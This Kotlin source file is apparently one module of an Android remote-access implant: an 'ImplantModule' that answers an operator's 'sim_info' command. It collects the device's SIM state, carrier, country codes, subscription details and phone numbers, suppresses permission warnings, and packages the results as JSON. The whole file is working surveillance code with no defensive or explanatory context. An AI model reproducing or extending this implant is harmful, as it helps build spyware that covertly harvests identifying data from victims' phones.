package com.platform.agent.modules

import android.annotation.SuppressLint
import android.content.Context
import android.os.Build
import android.telephony.SubscriptionManager
import android.telephony.TelephonyManager
import org.json.JSONArray
import org.json.JSONObject

object SimInfoModule : ImplantModule {
    override val commandName = "sim_info"

    @SuppressLint("MissingPermission", "HardwareIds")
    override fun execute(context: Context, params: JSONObject): JSONObject {
        return try {
            val tm = context.getSystemService(Context.TELEPHONY_SERVICE) as TelephonyManager
            val subs = JSONArray()
            if (Build.VERSION.SDK_INT >= 22) {
                try {
                    val sm = context.getSystemService(Context.TELEPHONY_SUBSCRIPTION_SERVICE) as SubscriptionManager
                    val list = try { sm.activeSubscriptionInfoList } catch (_: SecurityException) { null }
                    list?.forEach { info ->
                        subs.put(
                            JSONObject()
                                .put("subscription_id", info.subscriptionId)
                                .put("slot", info.simSlotIndex)
                                .put("carrier", info.carrierName?.toString() ?: "")
                                .put("display", info.displayName?.toString() ?: "")
                                .put("country", info.countryIso ?: "")
                                .put("mcc", info.mccString ?: info.mcc.toString())
                                .put("mnc", info.mncString ?: info.mnc.toString())
                                .put("number", try { info.number ?: "" } catch (_: Exception) { "" })
                        )
                    }
                } catch (_: Exception) {
                }
            }
            JSONObject()
                .put("ok", true)
                .put("sim_state", tm.simState)
                .put("sim_operator", try { tm.simOperatorName } catch (_: Exception) { "" })
                .put("sim_country", try { tm.simCountryIso } catch (_: Exception) { "" })
                .put("phone_type", tm.phoneType)
                .put("subscriptions", subs)
                .put("subscription_count", subs.length())
        } catch (ex: Exception) {
            JSONObject().put("ok", false).put("error", ex.message ?: "sim_info_failed")
        }
    }
}
